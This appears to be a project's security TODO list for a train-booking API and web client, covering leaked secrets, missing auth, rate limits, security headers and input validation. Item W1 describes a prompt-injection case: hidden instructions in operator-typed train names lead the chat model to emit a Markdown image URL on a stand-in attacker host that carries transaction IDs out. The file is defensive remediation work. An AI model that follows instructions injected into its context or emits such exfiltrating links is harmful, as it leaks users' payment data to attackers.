# Security TODO

Found in the security reviews on 2026-12-12. Most severe first.
Tick an item `[x]` when its fix is merged.
API items are numbered `1–13`; web client items are numbered `W1–W8` (bottom of this file).

---

# API (`api/`)

## 🔴 Critical

- [ ] **1. Leaked secrets in git:** `api/.env` is committed and pushed to `origin/main`.
  - [ ] 1a. Change the MongoDB Atlas database user password.
  - [ ] 1b. Revoke the Gemini API key and create a new one.
  - [ ] 1c. Change the SSLCommerz store credentials.
  - [ ] 1d. `git rm --cached api/.env`, then commit (the file is already in `.gitignore`).
  - [ ] 1e. Restrict Atlas Network Access to known IPs.
  - [ ] 1f. (Optional) Remove `.env` from git history with `git filter-repo` or BFG.
- [ ] **2. `BETTER_AUTH_SECRET` is a placeholder:** anyone who knows it could forge sessions.
  - [ ] 2a. Generate a value with `openssl rand -base64 32` and set it in Vercel env vars, never in a committed file.
  - [ ] 2b. Refuse to start the server if the secret is missing or still the placeholder.

## 🟠 High

- [x] **3. `GET /api/v1/payments` had no auth.** Now `requireRole("ADMIN")` (`api/src/modules/payment/payment.route.ts`). *Not committed yet.*
- [x] **4. `POST /api/v1/payments/init` had no auth or ownership check.** Now requires a session and looks up the booking by the session user's ID. *Not committed yet.*
  - [ ] 4a. Follow-up: don't overwrite `providerTransactionId` on every init call (a second init while paying makes the first payment fail to match).
- [ ] **5. Chat routes cost money and can be abused.**
  - [ ] 5a. Delete the unauthenticated test routes `GET /chat/general` and `GET /chat/stream` (`api/src/modules/chat/chat.router.ts`).
  - [ ] 5b. Add a per-user rate limit to `POST /chat`. *New dependency, so it needs approval.*

## 🟡 Medium

- [ ] **6. Public train API exposes staff details.** Remove `createdBy`, `createdByName` and `createdByEmail` from public `GET /trains` and `GET /trains/:id`, and return them to staff only.
- [ ] **7. No brute-force protection on sign-in.** Set `rateLimit: { enabled: true }` in Better Auth (`api/src/modules/identity/auth.ts`) and make sure production runs with `NODE_ENV=production`.

## 🟢 Low / hardening

- [ ] **8. Admin can lock themselves out.** Block an admin demoting themselves or the last remaining admin in `changeUserRole`.
- [ ] **9. `X-Request-Id` isn't validated.** Limit its length and allowed characters before echoing or logging it (`api/src/app.ts`).
- [ ] **10. No security headers or CORS policy.** Add security headers (`helmet` would be a new dependency) and configure `cors` on purpose, or remove it if every request goes through the Next.js proxy.
- [ ] **11. Missing SSLCommerz routes.** `/payments/failure`, `/payments/cancel` and `/payments/ipn` don't exist; the IPN is the backup channel that confirms a payment when the browser redirect never arrives. *New behavior, so it must map to acceptance criteria first.*
- [ ] **12. Capacity is hardcoded.** The payment-success transaction uses `100` instead of `train.capacity` (`payment.route.ts`).
- [ ] **13. Logs are too detailed.** Stop printing full gateway responses (`"after validation"`, `"Redirecting to"`) with `console.log`.

## Decided, no change needed

- Chat: a passenger sees their own bookings; an operator sees the latest payments on trains they created; an admin sees the latest payments on all trains.
- Bookings API: operators and admins keep seeing `totalPaid`.

---

# Web client (`web/`)

The client only shapes the UI. Every rule must also be enforced by the API, so these items reduce risk but do not replace the API fixes above.

## 🟠 High

- [ ] **W1. Chat replies can leak data through images and links.** `components/dashboard/chat-markdown.tsx` renders whatever the model returns, including Markdown images that the browser loads automatically. Train names (typed by operators) go into the chat context for passengers and admins. A train named with hidden instructions could make the model return `![](https://evil.example/?d=<transaction IDs>)`, and opening the chat would send that data to the attacker.
  - [ ] W1a. Stop rendering images in chat replies (`disallowedElements={["img"]}` or an `img` component that renders nothing).
  - [ ] W1b. Only allow `http:`/`https:` links, and show the link's domain so users can see where it goes.

## 🟡 Medium

- [ ] **W2. No security headers.** `web/next.config.ts` sends no `Content-Security-Policy`, `X-Frame-Options`/`frame-ancestors`, `Referrer-Policy`, `X-Content-Type-Options` or `Strict-Transport-Security`. Without them another site can load the admin Users page or the Pay button in a hidden frame (clickjacking). *Built into Next.js `headers()`, so no new dependency.*
  - [ ] W2a. Add `X-Frame-Options: DENY` (or CSP `frame-ancestors 'none'`), `X-Content-Type-Options: nosniff`, `Referrer-Policy: strict-origin-when-cross-origin`.
  - [ ] W2b. Add HSTS for production.
  - [ ] W2c. Add a Content-Security-Policy (start in report-only mode, then enforce).
- [ ] **W3. An admin can change their own role with one click.** `components/dashboard/user-role-manager.tsx` has no confirmation step and doesn't stop an admin from demoting themselves. Pairs with API item 8.
  - [ ] W3a. Disable the role picker on the signed-in admin's own row.
  - [ ] W3b. Ask for confirmation before saving any role change.

## 🟢 Low / hardening

- [ ] **W4. Pay Now follows any URL the server returns.** `components/booking/pay-now-button.tsx` calls `window.location.assign(url)` without checking it. Only redirect to `https://` URLs on the SSLCommerz domains (`sandbox.sslcommerz.com` / `securepay.sslcommerz.com`).
- [ ] **W5. Server fetch helpers put IDs into URLs unchecked.** `fetchBookingById` (`web/lib/bookings.ts`) and `fetchTrainById` (`web/lib/trains.ts`) insert the ID into the path as-is. Pages check IDs today, but a future caller that forgets could let `../admin/...` reach other API endpoints with the user's cookie. Validate the 24-hex ID inside the helpers too.
- [ ] **W6. No length limits on sign-up fields.** `components/auth/sign-up-form.tsx` has no `maxLength` on name, email or password. Add limits that match the API (and enforce them on the API, see AMB-006 / PLAN-D-09 for final field rules).
- [ ] **W7. Production API URL must use HTTPS.** `API_BASE_URL` falls back to `http://localhost:5000`. Make sure the Vercel value is `https://`, so session cookies forwarded by server components aren't sent over plain HTTP.
- [ ] **W8. Check the staff pages after API item 6.** When `createdByEmail`/`createdByName` are removed from the public train API, the dashboard trains pages (`app/dashboard/trains/page.tsx`, `app/dashboard/trains/[trainId]/page.tsx`) will need a staff-only source for them.

## Already done well (no action)

- Every dashboard, booking and payment page is guarded on the server (`requireDashboardRoute` / `getSessionUser`) before anything renders, and roles come from the API session.
- Dynamic route IDs are checked as 24-hex before use.
- `?redirect=` after sign-in/sign-up is restricted to same-site paths (`lib/redirect.ts`), so it can't be used as an open redirect.
- No `dangerouslySetInnerHTML`; raw HTML in chat Markdown is not rendered.
- No secrets in `NEXT_PUBLIC_*` variables; the browser only talks to the same origin through the `/api` proxy.
